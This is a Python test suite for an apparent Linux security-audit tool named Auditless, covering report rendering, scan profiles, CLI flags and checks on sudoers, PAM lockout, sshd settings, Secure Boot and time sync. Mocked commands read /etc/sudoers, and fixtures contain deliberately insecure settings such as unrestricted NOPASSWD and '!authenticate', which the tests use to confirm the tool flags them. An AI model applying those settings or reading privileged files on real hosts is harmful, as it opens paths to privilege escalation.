        result = gather_sudoers_info(mock_ssh)

        assert "user" in result or "ALL" in result


class TestJSONOutput:
    """Tests for JSON output format"""

    def _base_system(self):
        return SystemInfo(
            hostname="testhost",
            kernel="5.15.0-58",
            os="Ubuntu 22.04",
            uptime="up 5 days",
            users="2",
        )

    def test_json_output_structure(self):
        """Test JSON output has required structure"""
        system = self._base_system()
        checks = [
            CheckResult(
                category="Storage",
                item="Disk usage",
                status="pass",
                details="45% used",
                recommendation="No action",
                test_id="STOR-6310",
            )
        ]
        ports = [PortStatus(port=22, open=True, reason="ssh")]

        json_output = render_report_json(system, checks, ports, None)
        report = json.loads(json_output)

        assert "scan_info" in report
        assert "system" in report
        assert "summary" in report
        assert "hardening_by_category" in report
        assert "checks" in report
        assert "ports" in report

    def test_json_output_scan_info(self):
        """Test scan_info section"""
        system = self._base_system()
        json_output = render_report_json(system, [], [], None)
        report = json.loads(json_output)

        assert report["scan_info"]["scanner"] == "Auditless"
        assert "generated_at" in report["scan_info"]
        assert "version" in report["scan_info"]

    def test_json_output_system_info(self):
        """Test system section"""
        system = self._base_system()
        json_output = render_report_json(system, [], [], None)
        report = json.loads(json_output)

        assert report["system"]["hostname"] == "testhost"
        assert report["system"]["os"] == "Ubuntu 22.04"
        assert report["system"]["kernel"] == "5.15.0-58"

    def test_json_output_summary_calculations(self):
        """Test summary statistics calculation"""
        system = self._base_system()
        checks = [
            CheckResult("Cat1", "Test1", "pass", "OK", "None", "T1"),
            CheckResult("Cat2", "Test2", "warn", "Warning", "Fix it", "T2"),
            CheckResult("Cat3", "Test3", "fail", "Failed", "Fix now", "T3"),
        ]
        json_output = render_report_json(system, checks, [], None)
        report = json.loads(json_output)

        assert report["summary"]["total_checks"] == 3
        assert report["summary"]["passed"] == 1
        assert report["summary"]["warned"] == 1
        assert report["summary"]["failed"] == 1
        assert 0 <= report["summary"]["hardening_index"] <= 100

    def test_json_output_checks_include_test_ids(self):
        """Test that checks include test IDs"""
        system = self._base_system()
        checks = [
            CheckResult("Storage", "Disk", "pass", "OK", "None", test_id="STOR-6310")
        ]
        json_output = render_report_json(system, checks, [], None)
        report = json.loads(json_output)

        assert len(report["checks"]) == 1
        assert report["checks"][0]["test_id"] == "STOR-6310"
        assert report["checks"][0]["category"] == "Storage"

    def test_json_output_ports_section(self):
        """Test ports section structure"""
        system = self._base_system()
        ports = [
            PortStatus(port=22, open=True, reason="ssh"),
            PortStatus(port=80, open=True, reason="http"),
            PortStatus(port=443, open=False, reason="filtered"),
        ]
        json_output = render_report_json(system, [], ports, None)
        report = json.loads(json_output)

        assert report["ports"]["scanned"] == 3
        assert report["ports"]["open"] == 2
        assert len(report["ports"]["open_ports"]) == 2
        assert report["ports"]["open_ports"][0]["port"] == 22

    def test_json_output_valid_json(self):
        """Test that output is valid JSON"""
        system = self._base_system()
        json_output = render_report_json(system, [], [], None)

        # Should not raise exception
        report = json.loads(json_output)
        assert isinstance(report, dict)


class TestConfigurationSystem:
    """Tests for profile/configuration system"""

    def test_config_import_available(self):
        """Test that config module is importable"""
        try:
            from auditless import config

            assert hasattr(config, "ScanProfile")
            assert hasattr(config, "load_profile")
            assert hasattr(config, "should_skip_test")
        except ImportError:
            pytest.skip("PyYAML not installed, config system unavailable")

    def test_scan_profile_creation(self):
        """Test creating ScanProfile"""
        try:
            from auditless.config import ScanProfile

            profile = ScanProfile(
                name="test",
                skip_tests={"TEST-1", "TEST-2"},
                skip_categories={"Storage"},
            )

            assert profile.name == "test"
            assert "TEST-1" in profile.skip_tests
            assert "Storage" in profile.skip_categories
        except ImportError:
            pytest.skip("PyYAML not installed")

    def test_should_skip_test_by_id(self):
        """Test skipping by test ID"""
        try:
            from auditless.config import ScanProfile, should_skip_test

            profile = ScanProfile(skip_tests={"STOR-6310"})

            assert should_skip_test("STOR-6310", "Storage", profile) is True
            assert should_skip_test("MEM-2914", "Memory", profile) is False
        except ImportError:
            pytest.skip("PyYAML not installed")

    def test_should_skip_test_by_category(self):
        """Test skipping by category"""
        try:
            from auditless.config import ScanProfile, should_skip_test

            profile = ScanProfile(skip_categories={"Storage", "Memory"})

            assert should_skip_test("STOR-6310", "Storage", profile) is True
            assert should_skip_test("MEM-2914", "Memory", profile) is True
            assert should_skip_test("CPU-1620", "CPU/Load", profile) is False
        except ImportError:
            pytest.skip("PyYAML not installed")

    def test_should_skip_test_only_mode(self):
        """Test only_tests exclusive mode"""
        try:
            from auditless.config import ScanProfile, should_skip_test

            profile = ScanProfile(only_tests={"STOR-6310", "MEM-2914"})

            assert should_skip_test("STOR-6310", "Storage", profile) is False
            assert should_skip_test("MEM-2914", "Memory", profile) is False
            assert should_skip_test("CPU-1620", "CPU/Load", profile) is True
        except ImportError:
            pytest.skip("PyYAML not installed")

    def test_load_profile_from_yaml(self):
        """Test loading profile from YAML file"""
        try:
            from auditless.config import load_profile

            with tempfile.NamedTemporaryFile(
                mode="w", suffix=".yaml", delete=False
            ) as f:
                f.write("""
name: "test-profile"
description: "Test profile"
skip_tests:
  - STOR-6310
  - MEM-2914
skip_categories:
  - "Malware Detection"
timeout: 15
verbose: true
""")
                profile_path = f.name

            try:
                profile = load_profile(profile_path)

                assert profile.name == "test-profile"
                assert "STOR-6310" in profile.skip_tests
                assert "Malware Detection" in profile.skip_categories
                assert profile.timeout == 15
                assert profile.verbose is True
            finally:
                Path(profile_path).unlink(missing_ok=True)
        except ImportError:
            pytest.skip("PyYAML not installed")


class TestCLIEnhancements:
    """Tests for enhanced CLI features"""

    def test_parser_has_format_option(self):
        """Test that --format option exists"""
        parser = build_parser()
        args = parser.parse_args(["host", "user", "pass", "--format", "json"])

        assert args.format == "json"

    def test_parser_format_choices(self):
        """Test format argument accepts valid choices"""
        parser = build_parser()

        args_text = parser.parse_args(["host", "user", "pass", "--format", "text"])
        assert args_text.format == "text"

        args_md = parser.parse_args(["host", "user", "pass", "--format", "md"])
        assert args_md.format == "md"

        args_json = parser.parse_args(["host", "user", "pass", "--format", "json"])
        assert args_json.format == "json"

    def test_parser_has_profile_option(self):
        """Test that --profile option exists"""
        parser = build_parser()
        args = parser.parse_args(["host", "user", "pass", "--profile", "test.yaml"])

        assert args.profile == "test.yaml"

    def test_parser_profile_optional(self):
        """Test that profile is optional"""
        parser = build_parser()
        args = parser.parse_args(["host", "user", "pass"])

        assert args.profile is None


class TestCheckResultWithTestID:
    """Tests for CheckResult with test_id field"""

    def test_check_result_has_test_id_field(self):
        """Test that CheckResult includes test_id"""
        result = CheckResult(
            category="Test",
            item="Test Item",
            status="pass",
            details="Details",
            recommendation="Recommendation",
            test_id="TEST-1234",
        )

        assert result.test_id == "TEST-1234"

    def test_check_result_test_id_defaults_to_empty(self):
        """Test that test_id defaults to empty string"""
        result = CheckResult(
            category="Test",
            item="Test Item",
            status="pass",
            details="Details",
            recommendation="Recommendation",
        )

        assert result.test_id == ""


class TestHardeningIndex:
    """Tests for hardening index calculation"""

    def test_calculate_hardening_index_all_pass(self):
        """Test hardening index when all checks pass"""
        checks = [
            CheckResult(
                category="Security",
                item="Check 1",
                status="pass",
                details="Details",
                recommendation="Recommendation",
            ),
            CheckResult(
                category="Security",
                item="Check 2",
                status="pass",
                details="Details",
                recommendation="Recommendation",
            ),
        ]
        from auditless.report import calculate_hardening_index

        index = calculate_hardening_index(checks)
        assert index["overall_index"] == 100

    def test_calculate_hardening_index_with_warnings(self):
        """Test hardening index with warnings"""
        checks = [
            CheckResult(
                category="Security",
                item="Check 1",
                status="pass",
                details="Details",
                recommendation="Recommendation",
            ),
            CheckResult(
                category="Security",
                item="Check 2",
                status="warn",
                details="Details",
                recommendation="Recommendation",
            ),
        ]
        from auditless.report import calculate_hardening_index

        index = calculate_hardening_index(checks)
        # 1 pass (100%) + 1 warn (50%) = 75%
        assert index["overall_index"] == 75

    def test_calculate_hardening_index_with_failures(self):
        """Test hardening index with failures"""
        checks = [
            CheckResult(
                category="Security",
                item="Check 1",
                status="pass",
                details="Details",
                recommendation="Recommendation",
            ),
            CheckResult(
                category="Security",
                item="Check 2",
                status="fail",
                details="Details",
                recommendation="Recommendation",
            ),
        ]
        from auditless.report import calculate_hardening_index

        index = calculate_hardening_index(checks)
        # 1 pass (100%) + 1 fail (0%) = 50%
        assert index["overall_index"] == 50

    def test_calculate_hardening_index_excludes_unknown(self):
        """Unknown results count separately and never move the index."""
        checks = [
            CheckResult(
                category="Security",
                item="Check 1",
                status="pass",
                details="Details",
                recommendation="Recommendation",
            ),
            CheckResult(
                category="Privilege",
                item="Check 2 skipped (unprivileged)",
                status="unknown",
                details="Details",
                recommendation="Recommendation",
            ),
        ]
        from auditless.report import calculate_hardening_index

        index = calculate_hardening_index(checks)
        assert index["unknown"] == 1
        assert index["total_checks"] == 2
        # 1 pass assessed alone = 100 (unknown excluded, not 50/66)
        assert index["overall_index"] == 100

    def test_calculate_hardening_index_all_unknown(self):
        """Nothing assessed scores 0 with everything counted unknown."""
        checks = [
            CheckResult(
                category="Scan",
                item="Check 1 timed out",
                status="unknown",
                details="Details",
                recommendation="Recommendation",
            ),
        ]
        from auditless.report import calculate_hardening_index

        index = calculate_hardening_index(checks)
        assert index["overall_index"] == 0
        assert index["unknown"] == 1


class TestProfileLoading:
    """Tests for profile loading functionality"""

    def test_load_nonexistent_profile_raises_error(self):
        """Test that loading nonexistent profile raises error"""
        from auditless.config import load_profile

        with pytest.raises(FileNotFoundError):
            load_profile("/nonexistent/profile.yaml")

    def test_load_profile_with_invalid_yaml_fails_gracefully(self):
        """Test that invalid YAML is handled properly"""
        from auditless.config import load_profile

        with tempfile.NamedTemporaryFile(mode="w", suffix=".yaml", delete=False) as f:
            f.write("invalid: [yaml content\n")
            f.flush()
            temp_path = f.name

        try:
            with pytest.raises(Exception):
                load_profile(temp_path)
        finally:
            Path(temp_path).unlink()

    def test_create_default_profile(self):
        """Test creating default profile"""
        from auditless.config import create_default_profile

        with tempfile.TemporaryDirectory() as tmpdir:
            output_path = Path(tmpdir) / "default.yaml"
            create_default_profile(str(output_path))
            assert output_path.exists()
            content = output_path.read_text(encoding="utf-8")
            assert "skip_tests:" in content or "only_tests:" in content


class TestSystemInfoGathering:
    """Tests for system information gathering"""

    def test_system_info_structure(self):
        """Test that SystemInfo has required fields"""
        system_info = SystemInfo(
            hostname="test-host",
            os="Linux",
            kernel="5.10.0",
            uptime="10 days",
            users="2 users",
        )
        assert system_info.hostname == "test-host"
        assert system_info.os == "Linux"
        assert system_info.kernel == "5.10.0"
        assert system_info.uptime == "10 days"
        assert system_info.users == "2 users"


class TestJSONReportValidation:
    """Tests for JSON report structure and validation"""

    def test_json_report_structure(self):
        """Test that JSON report has required structure"""
        system_info = SystemInfo(
            hostname="test-host",
            os="Linux",
            kernel="5.10.0",
            uptime="10 days",
            users="2 users",
        )
        checks = [
            CheckResult(
                category="Security",
                item="Test Check",
                status="pass",
                details="Details",
                recommendation="Recommendation",
                test_id="TEST-001",
            ),
        ]

        report = render_report_json(
            system_info,
            checks,
            [],
        )

        data = json.loads(report)
        assert "scan_info" in data
        assert "system" in data
        assert "summary" in data
        assert "checks" in data

    def test_json_report_checks_contain_test_ids(self):
        """Test that checks in JSON report include test IDs"""
        system_info = SystemInfo(
            hostname="test-host",
            os="Linux",
            kernel="5.10.0",
            uptime="10 days",
            users="2 users",
        )
        checks = [
            CheckResult(
                category="Security",
                item="Test Check",
                status="pass",
                details="Details",
                recommendation="Recommendation",
                test_id="AUTH-9328",
            ),
        ]

        report = render_report_json(
            system_info,
            checks,
            [],
        )

        data = json.loads(report)
        assert len(data["checks"]) > 0
        assert "test_id" in data["checks"][0]

    def test_json_report_has_hardening_summary(self):
        """Test that JSON report includes hardening summary"""
        system_info = SystemInfo(
            hostname="test-host",
            os="Linux",
            kernel="5.10.0",
            uptime="10 days",
            users="2 users",
        )
        checks = [
            CheckResult(
                category="Security",
                item="Test Check",
                status="pass",
                details="Details",
                recommendation="Recommendation",
            ),
        ]

        report = render_report_json(
            system_info,
            checks,
            [],
        )

        data = json.loads(report)
        assert "summary" in data
        assert "total_checks" in data["summary"]
        assert "passed" in data["summary"]


class TestErrorHandling:
    """Tests for error handling in critical functions"""

    def test_check_result_creation_with_defaults(self):
        """Test creating CheckResult with default values"""
        result = CheckResult(
            category="Security",
            item="Test Check",
            status="pass",
            details="Details",
            recommendation="Recommendation",
        )
        assert result.status == "pass"
        assert result.test_id == ""

    def test_text_report_rendering(self):
        """Test basic text report rendering"""
        system_info = SystemInfo(
            hostname="test-host",
            os="Linux",
            kernel="5.10.0",
            uptime="10 days",
            users="2 users",
        )
        checks = [
            CheckResult(
                category="Security",
                item="Test Check",
                status="pass",
                details="All good",
                recommendation="Keep monitoring",
            ),
        ]

        # render_report returns a single string
        text_output = render_report(system_info, checks, [])
        assert isinstance(text_output, str)
        assert len(text_output) > 0
        assert "test-host" in text_output or "Security" in text_output


class TestPerformanceOptimizations:
    """Tests for performance features like command caching."""

    def test_command_cache_stores_results(self):
        """Test that command cache stores and retrieves results."""
        from auditless.checks import enable_command_cache

        enable_command_cache()
        reset_command_cache()

        # Create a mock SSH session
        mock_ssh = MagicMock()
        mock_ssh._client = MagicMock()
        mock_ssh._client.exec_command.return_value = (
            MagicMock(write=MagicMock(), flush=MagicMock(), close=MagicMock()),
            MagicMock(
                read=MagicMock(return_value=b"test output"),
                channel=MagicMock(
                    exit_status_ready=MagicMock(return_value=True),
                    recv_exit_status=MagicMock(return_value=0),
                ),
            ),
            MagicMock(read=MagicMock(return_value=b"")),
        )

        # Simulate running a command through _run
        from auditless.checks import _run

        cmd = "test command"
        result = _run(mock_ssh, cmd, use_cache=True)

        # Verify result structure
        assert isinstance(result, tuple)
        assert len(result) == 3  # (exit_code, stdout, stderr)

    def test_cache_cleared_between_sessions(self):
        """Test that cache can be cleared for new sessions."""
        from auditless.checks import _COMMAND_CACHE

        reset_command_cache()
        assert len(_COMMAND_CACHE) == 0

        reset_command_cache()
        assert len(_COMMAND_CACHE) == 0


class TestEdgeCases:
    """Tests for edge cases and boundary conditions."""

    def test_empty_check_results_render(self):
        """Test rendering with empty check results."""
        system_info = SystemInfo(
            hostname="test-host",
            os="Ubuntu 22.04",
            kernel="5.15.0",
            uptime="1 day",
            users="1",
        )

        # Empty checks list
        output = render_report(system_info, [], [])
        assert isinstance(output, str)
        assert len(output) > 0

    def test_check_result_with_empty_details(self):
        """Test CheckResult with empty details field."""
        check = CheckResult(
            category="Test",
            item="Empty Details Check",
            status="pass",
            details="",
            recommendation="None",
        )

        assert check.details == ""
        assert check.status == "pass"

    def test_check_result_with_special_characters(self):
        """Test CheckResult handles special characters in details."""
        special_chars = "!@#$%^&*()_+-=[]{}|;:',.<>?/`~"
        check = CheckResult(
            category="Special",
            item="Unicode Test: 你好 мир",
            status="pass",
            details=f"Details with special chars: {special_chars}",
            recommendation="Keep safe",
        )

        assert special_chars in check.details
        assert "你好" in check.item
        assert "мир" in check.item

    def test_system_info_with_special_values(self):
        """Test SystemInfo with unusual but valid values."""
        system = SystemInfo(
            hostname="server-with-many-dots.example.com.local",
            os="Custom-Linux-Distro-v1.2.3",
            kernel="6.0.0-rc1+",
            uptime="365 days, 23 hours",
            users="0",  # No logged in users
        )

        assert len(system.hostname) > 20
        assert "Custom" in system.os
        assert system.users == "0"


if __name__ == "__main__":
    pytest.main([__file__, "-v"])


def test_main_only_tests_filters_to_subset(monkeypatch, tmp_path):
    """--only-tests keeps matching IDs and drops everything else."""
    import json

    from auditless import cli

    TestMainScanOrchestration()._patch_all(monkeypatch)
    out = tmp_path / "r.json"
    argv = ["h", "u", "pw", "--format", "json", "--output", str(out)]
    assert cli.main(argv + ["--only-tests", "T-1"]) == 0
    report = json.loads(out.read_text(encoding="utf-8"))
    assert report["summary"]["total_checks"] == 1
    out2 = tmp_path / "r2.json"
    argv2 = ["h", "u", "pw", "--format", "json", "--output", str(out2)]
    assert cli.main(argv2 + ["--only-tests", "NOPE-0"]) == 0
    assert json.loads(out2.read_text(encoding="utf-8"))["summary"]["total_checks"] == 0


def test_main_skip_tests_drops_match(monkeypatch, tmp_path):
    """--skip-tests removes matching IDs and keeps the rest."""
    import json

    from auditless import cli

    TestMainScanOrchestration()._patch_all(monkeypatch)
    out = tmp_path / "r.json"
    argv = ["h", "u", "pw", "--format", "json", "--output", str(out)]
    assert cli.main(argv + ["--skip-tests", "T-1"]) == 0
    report = json.loads(out.read_text(encoding="utf-8"))
    assert report["summary"]["total_checks"] == 0
    out2 = tmp_path / "r2.json"
    argv2 = ["h", "u", "pw", "--format", "json", "--output", str(out2)]
    assert cli.main(argv2 + ["--skip-tests", "OTHER-9"]) == 0
    assert json.loads(out2.read_text(encoding="utf-8"))["summary"]["total_checks"] == 1


class TestCheckSudoersDAuditing:
    """Tests for sudoers drop-in auditing (AUTH-9341)."""

    _host_seq = 0

    def _session(self, routes):
        TestCheckSudoersDAuditing._host_seq += 1
        hostname = f"sudoers-test-{TestCheckSudoersDAuditing._host_seq}"
        from unittest.mock import Mock

        def fake_run(command, timeout=10.0):
            for key, response in routes:
                if key in command:
                    return response
            return 1, "", ""

        ssh = Mock()
        ssh._client = None
        ssh.hostname = hostname
        ssh.run = fake_run
        return ssh

    def test_no_sudo_passes(self):
        """Hosts without sudo are clean by definition."""
        from auditless.checks import check_sudoers_d_auditing

        ssh = self._session([("command -v sudo", (1, "", ""))])
        result = check_sudoers_d_auditing(ssh, "")
        assert result.status == "pass"
        assert "not installed" in result.details.lower()

    def test_clean_sudoers_passes(self):
        """Scoped config without NOPASSWD passes."""
        from auditless.checks import check_sudoers_d_auditing

        ssh = self._session(
            [
                ("command -v sudo", (0, "/usr/bin/sudo", "")),
                ("cat /etc/sudoers", (0, "root ALL=(ALL:ALL) ALL\n", "")),
                ("stat -c", (0, "440 0 /etc/sudoers\n", "")),
            ]
        )
        result = check_sudoers_d_auditing(ssh, "pw")
        assert result.status == "pass"

    def test_unrestricted_nopasswd_fails(self):
        """NOPASSWD: ALL is an auth bypass (fail)."""
        from auditless.checks import check_sudoers_d_auditing

        ssh = self._session(
            [
                ("command -v sudo", (0, "/usr/bin/sudo", "")),
                (
                    "cat /etc/sudoers",
                    (0, "deploy ALL=(ALL) NOPASSWD: ALL\n", ""),
                ),
                ("stat -c", (0, "440 0 /etc/sudoers\n", "")),
            ]
        )
        result = check_sudoers_d_auditing(ssh, "pw")
        assert result.status == "fail"
        assert "nopasswd" in result.details.lower()

    def test_scoped_nopasswd_warns(self):
        """Command-scoped NOPASSWD is a review item, not a failure."""
        from auditless.checks import check_sudoers_d_auditing

        ssh = self._session(
            [
                ("command -v sudo", (0, "/usr/bin/sudo", "")),
                (
                    "cat /etc/sudoers",
                    (0, "backup ALL=(ALL) NOPASSWD: /usr/bin/rsync\n", ""),
                ),
                ("stat -c", (0, "440 0 /etc/sudoers\n", "")),
            ]
        )
        result = check_sudoers_d_auditing(ssh, "pw")
        assert result.status == "warn"

    def test_authenticate_disabled_fails(self):
        """!authenticate anywhere fails closed."""
        from auditless.checks import check_sudoers_d_auditing

        ssh = self._session(
            [
                ("command -v sudo", (0, "/usr/bin/sudo", "")),
                ("cat /etc/sudoers", (0, "Defaults !authenticate\n", "")),
                ("stat -c", (0, "440 0 /etc/sudoers\n", "")),
            ]
        )
        result = check_sudoers_d_auditing(ssh, "pw")
        assert result.status == "fail"
        assert "!authenticate" in result.details

    def test_world_writable_sudoers_fails(self):
        """Group/world-writable sudoers files are a privesc vector."""
        from auditless.checks import check_sudoers_d_auditing

        ssh = self._session(
            [
                ("command -v sudo", (0, "/usr/bin/sudo", "")),
                ("cat /etc/sudoers", (0, "root ALL=(ALL:ALL) ALL\n", "")),
                ("stat -c", (0, "440 0 /etc/sudoers\n666 0 /etc/sudoers.d/x\n", "")),
            ]
        )
        result = check_sudoers_d_auditing(ssh, "pw")
        assert result.status == "fail"
        assert "writable" in result.details.lower()

    def test_commented_nopasswd_ignored(self):
        """Commented-out entries must not trip the check."""
        from auditless.checks import check_sudoers_d_auditing

        ssh = self._session(
            [
                ("command -v sudo", (0, "/usr/bin/sudo", "")),
                ("cat /etc/sudoers", (0, "# deploy ALL=(ALL) NOPASSWD: ALL\n", "")),
                ("stat -c", (0, "440 0 /etc/sudoers\n", "")),
            ]
        )
        result = check_sudoers_d_auditing(ssh, "pw")
        assert result.status == "pass"


class TestCheckPamFaillock:
    """Tests for PAM faillock / pwquality completeness (AUTH-9350)."""

    _host_seq = 0

    def _session(self, routes):
        from unittest.mock import Mock

        TestCheckPamFaillock._host_seq += 1
        hostname = f"pam-test-{TestCheckPamFaillock._host_seq}"

        def fake_run(command, timeout=10.0):
            for key, response in routes:
                if key in command:
                    return response
            return 1, "", ""

        ssh = Mock()
        ssh._client = None
        ssh.hostname = hostname
        ssh.run = fake_run
        return ssh

    def test_faillock_absent_warns(self):
        """No pam_faillock in stacks means no throttling (warn)."""
        from auditless.checks import check_pam_faillock

        ssh = self._session([("pam_faillock.so", (0, "", ""))])
        result = check_pam_faillock(ssh, "")
        assert result.status == "warn"
        assert "not enabled" in result.details.lower()

    def test_complete_config_passes(self):
        """Explicit deny/unlock_time/retry is clean."""
        from auditless.checks import check_pam_faillock

        ssh = self._session(
            [
                ("pam_faillock.so", (0, "auth required pam_faillock.so preauth", "")),
                (
                    "faillock.conf",
                    (0, "deny = 3\nunlock_time = 600\n", ""),
                ),
                ("pwquality", (0, "retry = 2\nminlen = 14\n", "")),
            ]
        )
        result = check_pam_faillock(ssh, "")
        assert result.status == "pass"

    def test_generous_deny_warns(self):
        """deny above 5 is called out."""
        from auditless.checks import check_pam_faillock

        ssh = self._session(
            [
                ("pam_faillock.so", (0, "auth required pam_faillock.so preauth", "")),
                (
                    "faillock.conf",
                    (0, "deny = 10\nunlock_time = 600\n", ""),
                ),
                ("pwquality", (0, "retry = 2\n", "")),
            ]
        )
        result = check_pam_faillock(ssh, "")
        assert result.status == "warn"
        assert "deny=10" in result.details

    def test_missing_values_warn(self):
        """Implicit defaults are flagged for explicitness."""
        from auditless.checks import check_pam_faillock

        ssh = self._session(
            [
                ("pam_faillock.so", (0, "auth required pam_faillock.so preauth", "")),
                ("faillock.conf", (0, "even_deny_root\n", "")),
                ("pwquality", (0, "minlen = 14\n", "")),
            ]
        )
        result = check_pam_faillock(ssh, "")
        assert result.status == "warn"
        assert "deny" in result.details.lower()
        assert "unlock_time" in result.details.lower()
        assert "retry" in result.details.lower()

    def test_excessive_retry_warns(self):
        """retry above 3 aids guessing."""
        from auditless.checks import check_pam_faillock

        ssh = self._session(
            [
                ("pam_faillock.so", (0, "auth required pam_faillock.so preauth", "")),
                (
                    "faillock.conf",
                    (0, "deny = 3\nunlock_time = 600\n", ""),
                ),
                ("pwquality", (0, "retry = 9\n", "")),
            ]
        )
        result = check_pam_faillock(ssh, "")
        assert result.status == "warn"
        assert "retry=9" in result.details


class TestCheckSSHConfigDirectives:
    """Tests for extended sshd hardening directives (SSH-7408 family)."""

    _host_seq = 0

    def _session(self, routes):
        from unittest.mock import Mock

        TestCheckSSHConfigDirectives._host_seq += 1
        hostname = f"sshd-test-{TestCheckSSHConfigDirectives._host_seq}"

        def fake_run(command, timeout=10.0):
            for key, response in routes:
                if key in command:
                    return response
            return 1, "", ""

        ssh = Mock()
        ssh._client = None
        ssh.hostname = hostname
        ssh.run = fake_run
        return ssh

    HARDENED_T = (
        "passwordauthentication no\npermitrootlogin no\nport 2222\n"
        "maxauthtries 4\nlogingracetime 60\nclientaliveinterval 300\n"
        "clientalivecountmax 3\nallowusers deploy\n"
    )
    DEFAULT_T = (
        "passwordauthentication yes\npermitrootlogin yes\nport 22\n"
        "maxauthtries 6\nlogingracetime 120\nclientaliveinterval 0\n"
        "clientalivecountmax 3\n"
    )

    def _by_item(self, results):
        return {r.item: r for r in results}

    def test_hardened_sshd_all_pass(self):
        """Fully hardened sshd -T passes every directive incl. rating."""
        from auditless.checks import check_ssh_config

        ssh = self._session([("sshd -T", (0, self.HARDENED_T, ""))])
        found = self._by_item(check_ssh_config(ssh, ""))
        for item in (
            "SSH access allow-list",
            "SSH MaxAuthTries",
            "SSH LoginGraceTime",
            "SSH ClientAlive",
        ):
            assert found[item].status == "pass", item
        assert found["SSH Security Rating"].status == "pass"
        assert "(9/9)" in found["SSH Security Rating"].details

    def test_default_sshd_warns_new_directives(self):
        """Stock defaults warn on all four new directives (Poor rating)."""
        from auditless.checks import check_ssh_config

        ssh = self._session([("sshd -T", (0, self.DEFAULT_T, ""))])
        found = self._by_item(check_ssh_config(ssh, ""))
        for item in (
            "SSH access allow-list",
            "SSH MaxAuthTries",
            "SSH LoginGraceTime",
            "SSH ClientAlive",
        ):
            assert found[item].status == "warn", item
        rating = found["SSH Security Rating"]
        assert rating.status == "warn"
        assert "Poor" in rating.details

    def test_grep_fallback_with_directives(self):
        """Config-grep path honors set directives and skips comments."""
        from auditless.checks import check_ssh_config

        ssh = self._session(
            [
                ("sshd -T", (1, "", "no sshd")),
                (
                    "grep -E",
                    (
                        0,
                        "#AllowUsers commented\nAllowUsers deploy\nMaxAuthTries 3\n",
                        "",
                    ),
                ),
            ]
        )
        found = self._by_item(check_ssh_config(ssh, ""))
        assert found["SSH access allow-list"].status == "pass"
        assert found["SSH MaxAuthTries"].status == "pass"

    def test_time_parser_units(self):
        """sshd time values parse across bare/s/m/h forms."""
        from auditless.checks import _parse_sshd_time

        assert _parse_sshd_time("60") == 60
        assert _parse_sshd_time("60s") == 60
        assert _parse_sshd_time("2m") == 120
        assert _parse_sshd_time("1h") == 3600
        assert _parse_sshd_time(None) is None
        assert _parse_sshd_time("bogus") is None


class TestCheckSecureBoot:
    """Tests for Secure Boot + module signature enforcement (BOOT-5124)."""

    _host_seq = 0

    def _session(self, routes):
        from unittest.mock import Mock

        TestCheckSecureBoot._host_seq += 1
        hostname = f"secureboot-test-{TestCheckSecureBoot._host_seq}"

        def fake_run(command, timeout=10.0):
            for key, response in routes:
                if key in command:
                    return response
            return 1, "", ""

        ssh = Mock()
        ssh._client = None
        ssh.hostname = hostname
        ssh.run = fake_run
        return ssh

    def test_no_efi_passes_not_applicable(self):
        """VMs/containers without EFI firmware pass (not applicable)."""
        from auditless.checks import check_secure_boot

        ssh = self._session([("[ -d /sys/firmware/efi ]", (0, "NOEFI", ""))])
        result = check_secure_boot(ssh, "")
        assert result.status == "pass"
        assert "not applicable" in result.details.lower()

    def test_enabled_and_enforced_passes(self):
        """Secure Boot on with enforced module signatures is clean."""
        from auditless.checks import check_secure_boot

        ssh = self._session(
            [
                ("[ -d /sys/firmware/efi ]", (0, "EFI", "")),
                (
                    "mokutil --sb-state",
                    (0, "SecureBoot enabled\n", ""),
                ),
                (
                    'grep -o "module',
                    (0, "BOOT_IMAGE=/vmlinuz module.sig_enforce=1 quiet\n", ""),
                ),
            ]
        )
        result = check_secure_boot(ssh, "")
        assert result.status == "pass"

    def test_disabled_warns(self):
        """Disabled Secure Boot is a hardening gap."""
        from auditless.checks import check_secure_boot

        ssh = self._session(
            [
                ("[ -d /sys/firmware/efi ]", (0, "EFI", "")),
                ("mokutil --sb-state", (0, "SecureBoot disabled\n", "")),
                ('grep -o "module', (0, "BOOT_IMAGE=/vmlinuz quiet\n", "")),
            ]
        )
        result = check_secure_boot(ssh, "")
        assert result.status == "warn"
        assert "disabled" in result.details.lower()

    def test_unenforced_signatures_warns(self):
        """Secure Boot without module enforcement is inconsistent."""
        from auditless.checks import check_secure_boot

        ssh = self._session(
            [
                ("[ -d /sys/firmware/efi ]", (0, "EFI", "")),
                ("mokutil --sb-state", (0, "SecureBoot enabled\n", "")),
                ('grep -o "module', (0, "BOOT_IMAGE=/vmlinuz quiet\n", "")),
            ]
        )
        result = check_secure_boot(ssh, "")
        assert result.status == "warn"
        assert "sig_enforce" in result.details.lower()

    def test_indeterminable_warns(self):
        """EFI present but unreadable state warns instead of passing."""
        from auditless.checks import check_secure_boot

        ssh = self._session(
            [
                ("[ -d /sys/firmware/efi ]", (0, "EFI", "")),
                ("mokutil --sb-state", (1, "", "")),
                ('grep -o "module', (1, "", "")),
            ]
        )
        result = check_secure_boot(ssh, "")
        assert result.status == "warn"
        assert "could not determine" in result.details.lower()


class TestCheckTimeSyncExtended:
    """Tests for extended time sync checks (TIME-3105). Report-only: never FAIL."""

    _host_seq = 0

    _TIMEDATECTL = "NTP=yes\nNTPSynchronized=yes\n"
    _CHRONY = (
        "CHRONY_PRESENT\n"
        "Reference ID    : 162.159.200.1 (time.cloudflare.com)\n"
        "System time     : 0.000012345 seconds slow of NTP time\n"
        "===AUTHDATA\n"
        "Name/IP address            Mode KeyID Type KLen Expiry\n"
        "time.cloudflare.com        NTS      1   15  256     88\n"
    )
    _CONFIG = (
        "FILE:/etc/chrony.conf\n"
        "pool time.cloudflare.com iburst nts\n"
        "ntstrustedcerts /etc/chrony/certs\n"
    )

    def _session(self, timedatectl="", chrony="", config="", timesync="", code=0):
        from unittest.mock import Mock

        TestCheckTimeSyncExtended._host_seq += 1
        hostname = f"timesync-test-{TestCheckTimeSyncExtended._host_seq}"

        def fake_run(command, timeout=10.0):
            if command.startswith("timedatectl show"):
                return code, timedatectl, ""
            if "command -v chronyc" in command:
                return 0, chrony, ""
            if "for f in /etc/chrony.conf" in command:
                return 0, config, ""
            if command.startswith("timedatectl timesync-status"):
                return code, timesync, ""
            return 0, "", ""

        ssh = Mock()
        ssh._client = None
        ssh.hostname = hostname
        ssh.run = fake_run
        return ssh

    def test_hardened_chrony_nts_passes(self):
        """Active NTP plus configured/active NTS and low skew passes."""
        from auditless.checks import check_time_sync_extended

        ssh = self._session(self._TIMEDATECTL, self._CHRONY, self._CONFIG)
        result = check_time_sync_extended(ssh)
        assert result.status == "pass"
        assert result.test_id == "TIME-3105"
